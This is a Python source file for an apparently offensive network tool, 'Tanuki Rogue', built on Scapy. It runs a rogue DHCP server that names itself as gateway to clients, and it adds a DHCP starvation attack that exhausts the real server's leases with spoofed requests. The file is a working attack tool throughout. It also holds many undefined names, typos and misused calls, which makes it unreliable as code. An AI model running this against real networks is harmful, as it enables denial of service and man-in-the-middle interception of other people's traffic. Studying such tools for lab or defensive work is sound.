from scapy.layers.inet import IP, UDP, Ether
from scapy.layers.dhcp import DHCP, BOOTP
from scapy.all import conf, get_if_hwaddr, AsyncSniffer
from scapy.sendrecv import sr1, sniff, send, sendp
from utils import utilities, config 
import rogue.utils.rogue_config as rogue_config
import random
import ipaddress
import secrets
import threading
import time





"""---UTILITY FUNCTIONS---
These are just basic bitch helper functions, not flashy but they work
"""
def check_xid(packet, expected_xid):
    return BOOTP in packet and packet[BOOTP].xid == expected_xid

def generate_random_mac():
    mac = bytearray(random.randbytes(6))
    #Set the unicast and locally administered bits 
    mac[0] |= 0x02 
    mac[0] &= 0xFE 
    #make it a mac string
    return ":".join(f"{byte:02x}" for byte in mac)


def generate_random_ip(net_object, excluded_ips, mac, host_dict):
    available_ips = net_object.num_addresses - 2
    offered_ip = ""
    while offered_ip == "" or offered_ip in excluded_ips:
        random_index = random.randint(1,available_ips)
        offered_ip = net_object[random_index]
    host_dict[mac] = offered_ip
    excluded_ips.add(offered_ip)
    return offered_ip





def update_starve_targets(acknowledgements, host_list):
    successful_acks = 0
    for mac, xid in acknowledgements: 
        if mac in host_list and host_list[mac] == val:
            host_list.pop()
            successful_acks += 1


def offer_to_request(packet):
    #build ether and IP to be broadcast and builds appropriate UDP layer
    packet_base = Ether(dst="ff:ff:ff:ff:ff:ff")/IP(src=null_ip, dst="255.255.255.255")/UDP(sport=68, dport=68)

    bootstrap_layer = packet[BOOTP]
    null_ip = "0.0.0.0"
    preserved_bp_fieldnames = ["chaddr", "xid", "htype", "hlen", "flags",]
    preserved_bp_fields = {}
    #Preserve the necessary fields from our offer packet
    for name in preserved_bp_fieldnames:
        preserved_bp_fields[name] = getattr(bootstrap_layer, name)
    #Set new appropriate fields for DHCPRequest
    new_bp_fields = {"op": 1, "yiaddr":null_ip, "giaddr":null_ip, "siaddr":null_ip, "sname":b"", "file":b""}
    #Combine our two dictionaries and unpack them into a new BOOTP layer 
    new_bootstrap = BOOTP(**(preserved_bp_fields | new_bp_fields)) 
    DHCP_options = [("message-type", "request"), ("server_id", packet[DHCP].getopt("server_id")), ("requested_addr", packet[BOOTP].yiaddr), "end"]
    new_DHCP = DHCP(options=DHCP_options)

    new_request = packet_base/new_bootstrap/new_DHCP

    return new_request



def generate_host_list(number_of_hosts):
    random_mac_set = {"00:00:00:00:00:00"}
    random_xid_set = {1234}
    random_mac = "00:00:00:00:00:0"
    random_xid = 1234
    random_hosts = {}
    for x in  range(available_ips): 
        while random_mac in random_mac_set or random_xid in random_xid_set:
            random_mac = generate_random_mac()
            random_xid = random.getrandbits(32)
            
        random_hosts[random_mac] = random_xid
    return random_hosts

def build_dhcp_from_params(client_dhcp, user_prefs=[]):
    new_dhcp = DHCP()
    for option in client_dhcp: 
        if isinstance(option, tuple):
            if option[0] == "message-type":
                match option[1]:
                    case "discover":
                        new_DHCP.options[0] = ("message-type", "offer")
                    case "request":
                        new_DHCP.options[0] = ("message-type", "acknowledgement")
            elif option[0] == "client_id":
                new_DHCP.options.add("client-id", option[1])


"""---PRN/FILTER FUNCTIONS---
These are all our call back functions for scapys sr1, sniff, asyncsniffer, etc 
They take in a packet and return that packet
"""

def detect_discover(packet):
    if packet.haslayer(DHCP) and packet.haslayer(UDP) and packet["UDP"].sport == 68: 
        if ("message-type", 1) in packet[DHCP].options or ("message-type", "discover") in packet[DHCP].options:
            return stop_sniff

def starve_sniff_offack(packet, host_list, acknowledgement_list):
    #Check for malformed packet/outlier thats not talking to us  
    if packet.haslayer(BOOTP) and hasattr(packet[BOOTP], "xid") and hasattr(packet[BOOTP], "chaddr"):
        host_key = packet[BOOTP].chaddr
        host_value = packet[BOOTP].xid
        if host_list[host_key] == host_value and packet.haslayer(DHCP):
            match packet[DHCP].getopt("message-type"):
                case 2 | "offer": 
                    request_packet = offer_to_request(packet)
                    sendp(request_packet)
                case 5 | "acknowledgement":
                    acknowledgement_dict.add(host_key, host_value)

            




"""---FEATURE FUNCTIONS---
Functions that handle optional features like lease starvation and chameleon attacks
The latter of which is a name I 100% made up. Ill find the real name eventually and change it accordingly"""

def dhcp_starve_loop(server, sub, random_discover, random_hosts):
    retry = 0
    acknowledgements = {}
    while retry < rogue_config.DHCP_STARVE_RETRY: 
        utilities.print_info("Initiating DHCP starvation for server at {server_ip} and subnet {subnet}")

        #Start the response sniffer in a separate thread first before firing off the discover requests 
        response_sniffer = AsyncSniffer(prn= lambda pkt: starve_sniff_offack(pkt, random_hosts, acknowledgements))
        response_sniffer.start()

        for mac, xid in random_hosts.items(): 
            #fill out the bootp info for the hosts 
            random_discover[BOOTP].chaddr = mac
            random_discover[BOOTP].xid = xid
            jitter = random.uniform(0,rogue_config.STARVE_JITTER_MAX)
            time.sleep(jitter)
            sendp(random_discover)

        #Pause the starve thread for a config set time limit before retrying 
        time.sleep(rogue_config.DHCP_STARVE_TIMEOUT)
        response_sniffer.stop()
        answered_hosts = get_shared_hosts(random_hosts, acknowledgements)
        if returned_hosts != random_hosts: 
            retry += 1
            retries_left = rogue_config.DHCP_STARVE_RETRY - retry
            print(f"{len(returned_hosts)} hosts acknowledged out of {len(random_hosts)}, {retries_left} attempts to remaining...")
            for host_mac, host_xid in random_hosts.items():
                if host_mac not in returned_hosts:
                    unanswered_hosts[host_mac] = host_xid





"""---MAIN THREAD/FUNCTION
This is where the party starts ;) 
We check our flags to see if we need to spin up a starvation thread
Then the rogue server is spun up and begins listeninggg"""
device_ip = None
subnet = None
def start_rogue_dhcp(router_ip=device_ip, server_ip=device_ip, dns_ip=device_ip, interface=str(conf.iface), lease_time=rogue_config.TEN_MIN_LEASE, starve=False, acc_observed=False):
    device_ip = utilities.get_ip(interface)
    subnet = utilities.get_subnetmask(interface)
    try:
        mac_address = config.MAC if config.MAC is not None else get_if_hwaddr(interface)
    except ValueError:
        utilities.print_warnin("Interface could not be found, check your network settings and try again!")
        return "interface_error"

    if starve:
        utilities.print_info("Attempting to detect legitimate DHCP server...")

        if mac_address is None or mac_address == "00:00:00:00:00:00":
            utilities.print_warning("MAC address could not be determined, try setting it manually in utils/config.py")
            utilities.print_warning("Skipping DHCP starvation/legitimate server masquerading due to missing mac, continuing with standard rogue DHCP...")
            starve = False

        # We craft a DHCPDISCOVER packet to try and determine the DHCP servers IP
        dhcp_bait = (
            Ether(dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(src=68, dst=67) /
            BOOTP(
                op=1,
                htype=1,
                hlen=6,
                xid=random.getrandbits(32),
                chaddr=mac_address,
                ciaddr="0.0.0.0",
                yiaddr="0.0.0.0",
            ) /
            DHCP(options=[
                ("message-type", "discover"),
                "end"
            ])
        )

        discover_sniff = sniff(
            filter="udp and (port 67 or port 68)",
            stop_filter=lambda pkt: check_xid(pkt, dhcp_bait[BOOTP].xid)
        )

        server_offer = discover_sniff[-1]

        if server_offer.haslayer(IP) and server_offer.haslayer(DHCP):
            responder_ip = server_offer[IP].src
            server_ip = None
            try:
                server_ip = server_offer[DHCP].getopt("server_id")
                utilities.print_info(f"DHCP server discovered at IP {server_ip}")

            except AttributeError:
                utilities.print_warning("The DHCP offer packet seems malformed, no server_id attribute found in the DHCP layer...")
                utilities.print_warning(f"Defaulting to the responding devices IP ({responder_ip}), though this may be a relay.")
        else:
            utilities.print_warning("DHCP server response is critically malformed, starvation unavailable. Try running the tool again.")
            utilities.print_warning("Proceeding with normal rogue server...")
            starve = False

        
        # We just reuse the dhcp_bait packet as the packet to be sent in the starvation attack
        # The mac and xids are modified within the main send loop so this is fine, its like a template and saves memory
        net = ipaddress.IPv4Network(f"{server_ip}/{subnet}", strict=False)
        available_ips = net.num_addresses() - 2

        # Per RFC standards 31 and 32 networks have 1 and 2 available hosts respectively
        if net.prefix != 31 and net.prefix != 32 and net.num_addresses > 255:
            utilities.print_warning("This network seems large, if starvation is taking a while try reducing the jitter.")
            utilities.print_warning("You can do this by modifying the STARVE_JITTER_MAX variable in src/rogue/utils/rogue_config.py")

        random_leases = generate_host_list(available_ips)
        random_leases_copy = dict(random_leases)
        starve_thread = threading.Thread(target=dhcp_starve_loop, args=(server_ip, subnet, dhcp_bait, random_leases))


    """---MAIN ROGUE SERVER BEHAVIOR STARTS HERE-----"""

    #We open up a persistant socket with a BOOTP bpf filter to prevent reopening a new socket every time a packet is sent
    sock = conf.L2listen(iface=interface, filter="udp and (port 67 or port 68)")
    if interface == conf.iface:
        interface = str(interface)
    server_ip = utilities.get_ip(interface)
    subnet = utilities.get_subnetmask(server_ip)
    

    lease_time = rogue_config.TEN_MIN_LEASE
    dns_ip = "8.8.8.8"
    net = ipaddress.IPv4Network(f"{server_ip}/{subnet}", strict=False)
    excluded_ips = set()
    host_list = {}

    #Nested prn= function for handling DHCP responses, this is because Scapy only allows a received packet as its sole argument
    #By defining it here we allow our above variables to be in scope, big headache avoider but wish that scapy would allow user parameters like libpcap
    #or similar libraries 
    def handle_response(packet):
        if not packet.haslayer(DHCP) or not packet.haslayer(BOOTP):
            return 
        #Make sure we're not processing any of our starvation dummies or their responses 
        if starve and packet[BOOTP].chaddr in random_leases_copy: 
            return
        
        base_layer = Ether(src=mac_address, dst="ff:ff:ff:ff:ff:ff")/IP(dst="255.255.255.255")/UDP(sport=67, dport=68)/BOOTP(siaddr=server_ip, htype=2, hlen=6)
        dhcp_layer = DHCP(options=[
                #Leave first option blank, we'll replace that first item as needed
                ("", ""),
                ("server_id", server_ip),
                ("router", server_ip),
                ("name_server", dns_ip),
                ("subnet_mask", subnet),
                ("lease_time", lease_time),
                "end"
                ])
        #Modify the transaction ID and mac address to match the detected client
        base_layer[BOOTP].xid = packet[BOOTP].xid
        base_layer[BOOTP].chaddr = packet[BOOTP].chaddr
        packet_mac = packet[BOOTP].chaddr
        for option in packet[DHCP].options: 
            if isinstance(option, tuple): 
                if option[0] == "message-type": 
                    match option[1]:
                        case 1 | "discover":

                            utilities.print_info(f"DHCP Discover detected from host at {packet_mac}.")
                            dhcp_layer.options[0] = ("message-type", "offer")
                            #Generate a random IP on the subnet and lease it out
                            base_layer[BOOTP].yiaddr = str(generate_random_ip(net, excluded_ips, packet_mac, host_list))
                            
                        case 3 | "request":
                            utilities.print_info(f"DHCP Request detected from host at {packet_mac}")
                            dhcp_layer.options[0] = ("message-type", "ack")
                            #Check if we were the ones who sent the offer, if so, modify the yiaddr with the random IP we generated earlier
                            requested_ip = None 
                            utilities.print_info("Attempting to determine requested IP...")
                            try: 
                                requested_ip = packet[DHCP].getopt("requested_addr")
                            except AttributeError:
                                utilities.print_info("Option 50 [Requested IP] is empty, falling back to bootstrap ciaddr...")
                            if requested_ip is not None: 
                                if packet_mac in host_list and requested_ip == host_list[packet_mac]: 
                                    utilites.print_info("Request matched to previous offer, sending acknowledgement...")
                                elif packet_mac in host_list and requested_ip != host_list[packet_mac]: 
                                    utilities.print_warning("Request matched to previous offer, but Option 50 is incongruent with offered IP")
                                    if not ack_obv: 
                                        utilities.print_warning("Ignoring observed Option 50 and assigning previously offered IP...")
                                        utilities.print_warning("You can change this before with --accept-observed")
                                    else: 
                                        base_layer[BOOTP].yiaddr = packet[DHCP].getopt("requested_addr")
                                else: 
                                    if requested_ip != "0.0.0.0": 
                                        utilities.print_info("Request detected but host not recognized, sending acknowledgement with observed Option 50 [Requested IP]...")
                                        base_layer[BOOTP].yiaddr = packet[DHCP].getopt("requested_addr")
                                        


                        case _: 
                            return
                    complete_packet = base_layer/dhcp_layer
                    print(complete_packet.show())
                    sendp(complete_packet, verbose=False)
                    utilities.print_info(f"Response of type {complete_packet[DHCP].getopt("message-type")} sent!")
                  
    try: 
        sniff(opened_socket=sock, prn=handle_response, store=False, verbose=False)
    except PermissionError:
        utilities.print_error("Tanuki Rogue must be run as root/admin, try using sudo or run the program in an adminstrator shell.")
    except KeyboardInterrupt:
        utilities.print_info("Ctrl+C detected, closing gracefully...")
    finally:
        sock.close()
        if starve:
            starve_thread.join()
utilities.print_info("Starting rogue DHCP server...")
start_rogue_dhcp()